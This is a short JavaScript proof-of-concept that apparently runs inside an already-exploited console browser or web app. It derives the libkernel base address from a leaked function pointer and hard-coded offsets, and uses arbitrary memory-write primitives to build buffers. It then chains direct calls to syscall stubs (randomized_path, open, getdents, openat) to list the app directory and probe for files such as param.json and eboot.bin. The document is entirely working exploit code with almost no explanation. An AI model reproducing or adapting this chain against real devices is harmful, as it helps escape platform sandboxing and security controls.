// Resolve the app directory with randomized_path(0,...), open it, list it,
// and try openat() for common filenames.
function poc_run() {
  const lkbase = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => lkbase + rva;
  const str = (s) => {
    const p = malloc(s.length + 1);
    for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i) & 0xff);
    write8(p + s.length, 0);
    return p;
  };
  const pbuf = malloc(0x100);
  for (let i = 0; i < 0x100; i++) write8(pbuf + i, 0);
  const plen = malloc(8); write64(plen, 0x100);
  const dbuf = malloc(0x1000);

  const rndpath = S(0x1c200); // 602 randomized_path
  const open = S(0x1bed0);    // 5
  const openat = S(0x1b390);  // 499
  const getdents = S(0x1d550); // 272

  const windows = (tag, addr) => {
    const out = [];
    for (let i = 0; i < 8; i++) out.push({ tag: tag + '_' + i, addr: addr + i * 64, length: 64 });
    return out;
  };

  globalThis.PROBE_OUTPUTS = [
    { tag: 'path', addr: pbuf, length: 64 },
    ...windows('dir', dbuf),
  ];

  return [
    { address: rndpath, args: [0, pbuf, plen], tag: 'randomized_path' },
    { address: open, args: [pbuf, 0, 0], tag: 'open_appdir' },
    { address: getdents, args: [5, dbuf, 0x1000], tag: 'getdents_appdir' },
    { address: openat, args: [5, str('param.json'), 0, 0], tag: 'oa_param' },
    { address: openat, args: [5, str('sce_sys/param.json'), 0, 0], tag: 'oa_scesys' },
    { address: openat, args: [5, str('index.html'), 0, 0], tag: 'oa_index' },
    { address: openat, args: [5, str('eboot.bin'), 0, 0], tag: 'oa_eboot' },
    { address: openat, args: [5, str('app.pkg'), 0, 0], tag: 'oa_pkg' },
  ];
}
